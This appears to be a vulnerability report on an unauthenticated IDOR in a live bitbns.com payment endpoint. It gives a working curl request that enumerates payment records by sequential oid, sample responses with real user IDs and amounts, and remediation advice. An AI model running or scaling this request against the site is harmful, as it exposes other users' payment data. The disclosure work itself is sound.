# bitbns /order/fetchPaymentWithBNSKYCStatusBitbns —— 零鉴权按 oid 遍历 payment 表

## 前置条件
- 零账号、零 Cookie、零 xsrf-token、零 KYC。
- 只需一个 `oid` 整数值：它就是 payment 表的自增主键（从 1 起）。
- 直连 `https://bitbns.com`（Cloudflare 前置，无需绕行）；不要经 mitm 代理，响应体被改写会让 md5 判据失效。
- 桌面浏览器 UA（Chrome/130 Windows）。

## 一、基线（零 Cookie 单发）
```bash
curl -sS -m 25 -X POST 'https://bitbns.com/order/fetchPaymentWithBNSKYCStatusBitbns' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'merchant_id=1&oid=1' -D - -o body.json
md5sum body.json
```
实测回显（200 / 284B / md5 `f00292fc17667c8fd8b65007413730e0`）：
```json
[{"status":1,"data":[{"payment_id":1,"user_id":67064,"amount_inr":5,
  "init_time":"2021-04-24T10:39:57.000Z","status":4,"client_id":1,
  "amt_usdt":0,"ref_number":"0","client_ref":"OKEXREF6318736",
  "address":"","hash":"","coin_id":54,"payment_method":"",
  "oid":1,"amount":0,"coin":"USDT"}]}]
```

## 二、oid 维抽样（只改 oid，其余请求完全一致）
| oid | HTTP | len | md5 | payment_id | user_id | amount_inr | init_time |
|---|---|---|---|---|---|---|---|
| 1 | 200 | 284 | f00292fc17667c8fd8b65007413730e0 | 1 | 67064 | 5 | 2021-04-24T10:39:57Z |
| 2 | 200 | 284 | c3281bea8580695f191fa586fc817825 | 2 | 67064 | 5 | 2021-04-24T10:40:37Z |
| 3 | 200 | 288 | 84448ea99987ee5b66d332641337071c | 3 | 1109349 | 100 | 2021-04-26T07:12:27Z |
| 5 | 200 | 289 | 3bb0c81f76aa85ab3d59dd296107d5d2 | 5 | 7 | 100 | 2021-04-26T08:43:23Z |
| 10 | 200 | 296 | 99cb6bd3acc470cb6114fb985e1dd6ee | 10 | 244275 | 500 | 2021-04-26T12:33:34Z |

判读：
- 5 个 oid 命中 **4 个不同 user_id**（67064 / 1109349 / 7 / 244275）⇒ 不是同一条记录回吐。
- `payment_id` **恒等于** `oid`，且 `init_time` 随 oid 单调递增 ⇒ oid 即连续自增主键，可整表铺开（本任务受边界限制只做点值抽样）。
- 不存在值：`oid=99999` → 24B `{"status":1,"data":[]}`，证明 `data` 非空即真实命中，而非模板回填。

## 三、会话无关对照（决定性）
带自有低权 A 会话（三枚 Cookie）+ 从 `XSRF-TOKEN` cookie 提取的 `xsrf-token` 头，同样 body `merchant_id=1&oid=1`：
→ 200 / 284B / **md5 与零 Cookie 那发逐字节相同**。
⇒ 该端点不消费会话状态、不校验 CSRF token，也没有任何「记录是否属于当前用户」的判定层。

## 四、影响边界（已核实，不夸大）
- 泄露字段：`payment_id`、`user_id`（内部数字 uid）、`amount_inr`、`amount`、`amt_usdt`、`init_time`、`status`、`coin`、`ref_number`、`client_ref`、`client_id`、`address`、`hash`。
- 样本中 `address`/`hash` 为空串，**未观察到钱包地址或链上 tx hash 实值**；不涉及口令、邮箱、手机号、KYC 文档或余额。
- 命中行均为 2021 年数据、`client_id=1`、`client_ref=OKEXREF6318736` ⇒ 该 client 下历史支付记录长期留存且可被匿名逐行读取。

## 五、未验证 / 交后续的线索
- 所有样本 `merchant_id` 均为 1，**未做 merchant 维对照**，`merchant_id` 是否参与 WHERE 未验。
- `client_id` / `client_ref` 可能构成另一条可枚举面。

## 六、修复
- 该端点应改为服务端从会话/签名上下文取 user_id，再对 `payment.user_id` 做归属过滤；
- 或直接下线此历史回调/对账端点，改由内部服务间鉴权（HMAC + 白名单）调用；
- 禁止以自增主键作为外部可传对象定位键（换 UUID 亦可降低可枚举性，但根治要靠归属校验）。

## 七、证据锚点
2026-11-13，ARTEX 执行机，6 发串行、间隔 1.6s、零写操作；明细 `/root/artex/data/tasks/226/i128598/sample_results.json`，脚本 `sample.py`。